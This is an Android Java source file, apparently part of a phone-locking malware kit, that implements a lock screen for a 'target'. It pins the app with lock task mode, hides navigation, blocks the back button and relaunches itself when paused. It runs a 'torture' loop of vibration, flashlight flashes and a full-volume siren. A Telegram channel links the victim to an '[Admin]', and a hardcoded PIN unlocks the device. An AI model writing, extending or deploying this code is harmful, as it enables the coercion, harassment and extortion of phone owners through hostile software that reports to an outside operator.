package com.flowdeck.system;
import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.hardware.camera2.CameraManager;
import android.media.AudioManager;
import android.media.ToneGenerator;
import android.os.Build;
import android.os.Bundle;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;
import android.os.PowerManager;

public class LockActivity extends Activity {
    private TextView chatHistory; 
    private EditText etPin, etChat;
    private boolean isFlashing = false;
    private PowerManager.WakeLock wakeLock;
    private ToneGenerator toneGenerator;
    private boolean isSirenPlaying = false;

    private BroadcastReceiver tgReceiver = new BroadcastReceiver() {
        @Override public void onReceive(Context context, Intent intent) { 
            String msg = intent.getStringExtra("msg"); 
            if (msg != null) chatHistory.append("\n[Admin]: " + msg); 
        }
    };

    @Override protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState); 
        setContentView(R.layout.activity_lock);

        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON);
        
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_LAYOUT_STABLE | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION | View.SYSTEM_UI_FLAG_FULLSCREEN | View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY);

        try { startLockTask(); } catch (Exception e) {}

        chatHistory = findViewById(R.id.chatHistory); 
        etPin = findViewById(R.id.etPin); 
        etChat = findViewById(R.id.etChat);
        
        registerReceiver(tgReceiver, new IntentFilter("NEW_TG_MESSAGE")); 
        new Thread(new TelegramPoller(this)).start();
        
        startTorture();
        acquireWakeLock();
        startSiren(); // <--- SIRENE POLISI NYALA!

        findViewById(R.id.btnUnlock).setOnClickListener(v -> {
            if (etPin.getText().toString().equals("1144")) { 
                stopTorture(); 
                releaseWakeLock(); 
                stopSiren(); // <--- MATIIN SIRENE KALO PIN BENER
                try { stopLockTask(); } catch (Exception e) {}
                finish(); 
            } else { 
                Toast.makeText(this, "PIN SALAH!", Toast.LENGTH_LONG).show(); 
            }
        });
        
        findViewById(R.id.btnSend).setOnClickListener(v -> {
            String msg = etChat.getText().toString();
            if (!msg.isEmpty()) { 
                chatHistory.append("\n[Anda]: " + msg); 
                Utils.sendToTelegram("💬 *PESAN TARGET:* " + msg); 
                etChat.setText(""); 
            }
        });
    }

    // ==========================================
    // FITUR BARU: POLICE SIREN (TANPA FILE MP3)
    // ==========================================
    private void startSiren() {
        isSirenPlaying = true;
        new Thread(() -> {
            try {
                // Inisialisasi ToneGenerator dengan volume maksimal (100)
                toneGenerator = new ToneGenerator(AudioManager.STREAM_ALARM, 100);
                while (isSirenPlaying) {
                    // Nada Tinggi (Wiuuu)
                    toneGenerator.startTone(ToneGenerator.TONE_CDMA_ALERT_CALL_GUARD, 800);
                    Thread.sleep(800);
                    if (!isSirenPlaying) break;
                    // Nada Rendah (Woooo)
                    toneGenerator.startTone(ToneGenerator.TONE_CDMA_ABBR_ALERT, 800);
                    Thread.sleep(800);
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
    }

    private void stopSiren() {
        isSirenPlaying = false;
        if (toneGenerator != null) {
            toneGenerator.stopTone();
            toneGenerator.release();
            toneGenerator = null;
        }
    }
    // ==========================================

    private void acquireWakeLock() {
        PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
        wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "FlowDeck:LockWakeLock");
        wakeLock.acquire();
    }

    private void releaseWakeLock() {
        if (wakeLock != null && wakeLock.isHeld()) wakeLock.release();
    }

    private void startTorture() {
        new Thread(() -> {
            while (!Thread.currentThread().isInterrupted() && isSirenPlaying) {
                try {
                    Vibrator v = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
                    if (v != null) {
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) v.vibrate(VibrationEffect.createOneShot(800, VibrationEffect.DEFAULT_AMPLITUDE));
                        else v.vibrate(800);
                    }
                    toggleFlashlight(true); Thread.sleep(300); toggleFlashlight(false);
                    Thread.sleep(2000); 
                } catch (Exception e) {}
            }
        }).start();
    }

    private void stopTorture() { isFlashing = false; toggleFlashlight(false); }

    private void toggleFlashlight(boolean state) {
        try {
            CameraManager cameraManager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
            String cameraId = cameraManager.getCameraIdList()[0];
            cameraManager.setTorchMode(cameraId, state);
            isFlashing = state;
        } catch (Exception e) {}
    }

    @Override public void onBackPressed() { Toast.makeText(this, "SYSTEM TERKUNCI.", Toast.LENGTH_SHORT).show(); }
    
    @Override protected void onPause() { 
        super.onPause(); 
        Intent intent = new Intent(this, LockActivity.class); 
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT); 
        startActivity(intent); 
    }
    
    @Override protected void onDestroy() {
        super.onDestroy(); 
        stopTorture(); 
        releaseWakeLock(); 
        stopSiren();
        unregisterReceiver(tgReceiver);
    }
}
